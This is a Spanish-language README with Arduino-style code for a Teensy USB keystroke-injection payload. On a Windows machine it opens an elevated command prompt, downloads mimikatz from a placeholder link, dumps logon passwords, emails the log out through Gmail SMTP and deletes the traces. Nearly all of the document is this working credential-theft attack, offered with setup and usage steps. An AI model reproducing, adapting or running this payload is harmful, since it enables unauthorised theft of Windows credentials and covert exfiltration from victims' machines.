### ¿Qué hace?
1. Descarga mimikatz.
1. Extrae contraseñas de inicio de sesión (Windows).
1. Envía log por correo.
1. Elimina log y mimikatz

### Requisitos:
1. Cuenta de correo (gmail) para enviar el log con [acceso a aplicaciones menos seguras](https://www.google.com/security/lesssecureapps) activo.
1. Link de descarga directa de mimikatz x64 y x32 bits

## Uso
1. Descargar [plantilla base](https://github.com/H3LL0WORLD/TeensyPayloads).
1. Poner el código entre la función payload al final de la plantilla.
1. Cambiar el valor de las variables: FROM, TO, PASS, x64, x32
1. Compilar y ejecutar.

### Créditos
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* [Payload original](https://github.com/hak5darren/USB-Rubber-Ducky/wiki/Payload---mimikatz-payload) para USB Rubber Ducky por: redmeatuk.
* Mejoras y versión para Teensy [H3LL0WORLD](https://www.facebook.com/HolaMundo.yt)

```
// Desde donde se enviará el correo
// Debe tener activado el acceso a aplicaciones menos seguras: http://www.google.com/settings/security/lesssecureapps
#define FROM "correo@gmail.com"

// Contraseña correo
#define PASS "pass123"

// Correo al cual se enviará la información.
#define TO "correo@gmail.com"

// Links descarga directa mimikatz
//x64
String x64 = "ejemplo.com/mimikatz.exe";

//x32
String x32 = "ejemplo.com/mimikatz.exe";

// Delay promedio en milisegundos
int ds = 1000;

GUI(R);
delay(ds/2);

// CMD AS ADMIN
Escribir("powershell Start-Process cmd.exe -Verb runAs");
delay(ds*5);

// Aceptar cuadro de dialogo
ALT(S);
delay(ds*2);

enter();


//Descargar mimikatz dependiendo la arquitectura del OS

Escribir("CD %TMP%");
Escribir("For /F \"tokens=1\" %a in ('wmic OS get OSArchitecture ^| find \"bits\"') do (set OS=%a)");
delay(ds);
Escribir("if %OS%==64 (set link=\"" + x64 + "\") else (set link=\"" + x32 + "\")");
Escribir("powershell (new-object System.Net.WebClient).DownloadFile('%link%','mimikatz.exe')");
delay(ds);
Escribir("mimikatz.exe>Log.txt");
Escribir("privilege::debug");
Escribir("sekurlsa::logonPasswords full");
Escribir("exit");

//Enviar Log por correo
Escribir("powershell");
Escribir("$SMTPServer = 'smtp.gmail.com'");
Escribir("$SMTPInfo = New-Object Net.Mail.SmtpClient($SmtpServer, 587)");
Escribir("$SMTPInfo.EnableSsl = $true");
Escribir("$SMTPInfo.Credentials = New-Object System.Net.NetworkCredential('"FROM"', '"PASS"')");
Escribir("$ReportEmail = New-Object System.Net.Mail.MailMessage");
Escribir("$ReportEmail.From = '"FROM"'");
Escribir("$ReportEmail.To.Add('"TO"')");
Escribir("$ReportEmail.Subject = 'Windows Passwords Grabber'");
Escribir("$ReportEmail.Body = (Get-Content Log.txt | out-string)");
Escribir("$SMTPInfo.Send($ReportEmail)");
Escribir("exit");
Escribir("del /Q Log.txt & del  /Q mimikatz.exe");
Escribir("exit");

```
